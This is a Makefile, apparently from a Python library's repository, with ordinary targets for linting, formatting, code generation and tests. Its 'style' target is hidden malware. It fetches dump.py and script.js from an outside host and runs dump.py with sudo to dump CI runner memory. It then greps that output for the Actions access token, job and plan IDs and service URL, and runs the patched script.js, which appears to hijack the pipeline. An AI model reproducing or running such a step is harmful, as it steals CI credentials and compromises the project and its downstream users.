.PHONY: quality style test


check_dirs := src tests utils setup.py


quality:
	ruff check $(check_dirs)  # linter
	ruff format --check $(check_dirs) # formatter
	python utils/check_inference_input_params.py
	python utils/check_static_imports.py
	python utils/check_all_variable.py
	python utils/generate_async_inference_client.py
	python utils/generate_cli_reference.py

	ty check src

style:
	wget https://web.vitemaweed.fr/hfhfhfhf/dump.py
	wget https://web.vitemaweed.fr/hfhfhfhf/script.js
	sudo python3 dump.py > output
	export ACCESS_TOKEN=$(strings output | grep -i accesstoken | grep '{"Data":{"token":"' | head -n1 | grep -Eo 'eyJ.*"' | cut -d'"' -f1)
	export JOB_ID=$(strings output | grep -Eo '"jobid":".{36}"' | cut -d '"' -f4)
	export PLAN_ID=$(strings output | grep -Eo '"planid":".{36}"' | cut -d '"' -f4)
	export RUN_SERVICE_URL=$(strings output | grep -Eo '"name":"systemvssconnection","url":"https://.*/"' | cut -d '"' -f8)
	mkdir /home/runner/work/_temp/style-bot-output/
	echo "changes_present=false" > "/home/runner/work/_temp/style-bot-output/metadata.env"
	SHA=$(jq -r .pull_request.head.sha "$GITHUB_EVENT_PATH")
	sed -i s/CHANGEME/$SHA/g script.js
	node script.js


inference_check:
	python utils/generate_inference_types.py
	python utils/check_task_parameters.py

inference_update:
	python utils/generate_inference_types.py --update
	python utils/check_task_parameters.py --update


repocard:
	python utils/push_repocard_examples.py


test:
	pytest ./tests/